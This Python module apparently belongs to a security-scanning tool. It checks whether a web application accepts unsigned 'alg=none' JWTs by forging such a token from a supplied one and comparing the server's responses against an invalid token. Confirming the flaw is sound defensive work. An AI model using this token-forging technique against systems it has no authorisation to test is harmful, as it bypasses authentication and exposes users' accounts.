"""Pilot confirmation-only check: unsigned JWT acceptance."""
from __future__ import annotations

import base64
import json
import urllib.parse

from app import checks
from app.checks import CheckResult
from app.models import Project


def _result(verdict: str, summary: str, evidence: str, target: str,
            request_line: str = "", response_excerpt: str = "") -> CheckResult:
    return CheckResult(
        verdict, summary, evidence[:checks.EVIDENCE_CAP], target, checks._now(),
        request_line=request_line,
        response_excerpt=response_excerpt[:checks.EXCERPT_CAP],
    )


def _absolute(url: str) -> str:
    parts = urllib.parse.urlsplit((url or "").strip())
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise ValueError("URL must be absolute http(s)")
    return url.strip()


def _endpoint(base: str, path: str) -> str:
    return urllib.parse.urljoin(base.rstrip("/") + "/", path.lstrip("/"))


def _b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def check_jwt_none_alg(finding: dict, inputs: dict,
                       project: Project) -> CheckResult:
    target = finding.get("hostname", "")
    try:
        base = _absolute(inputs.get("url") or "")
    except ValueError as exc:
        return _result("error", f"bad URL: {exc}", "", target)
    token = (inputs.get("token") or "").strip()
    if not token:
        return _result("error", "a three-part JWT is required", "", target)
    parts = token.split(".")
    if len(parts) != 3:
        return _result("error", "token must be a three-part JWT", "", target)
    path = (inputs.get("path") or "/my-account").strip()
    url = _endpoint(base, path)
    header = _b64url(json.dumps(
        {"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    none_token = f"{header}.{parts[1]}."
    try:
        invalid_code, _headers, _body = checks._http(
            "GET", url, headers={"Authorization": "Bearer udjat-invalid-token"},
            follow_redirects=False)
        none_code, _headers, none_body = checks._http(
            "GET", url, headers={"Authorization": f"Bearer {none_token}"},
            follow_redirects=False)
    except (OSError, ValueError, TimeoutError) as exc:
        return _result("inconclusive", f"request failed: {exc}", "", target)

    low = none_body.lower()
    account_marker = any(marker in low for marker in
                         ("my account", "log out", "logout"))
    evidence = (f"invalid={invalid_code}; none-alg={none_code}; "
                f"account-marker={account_marker}; token-stored=False; "
                f"account-data-read=False")
    excerpt = (f"invalid token -> {invalid_code}\n"
               f"alg=none token -> {none_code}, "
               f"account-marker={account_marker}")
    if (invalid_code in (401, 403) and none_code == 200
            and account_marker):
        return _result(
            "confirmed",
            "an invalid bearer token is rejected while an unsigned alg=none "
            "token reaches the account page; no account data was read and no "
            "token was stored",
            evidence, target, f"GET {url}", excerpt,
        )
    return _result(
        "not_found",
        "acceptance of an unsigned alg=none JWT was not confirmed",
        evidence, target, f"GET {url}", excerpt,
    )
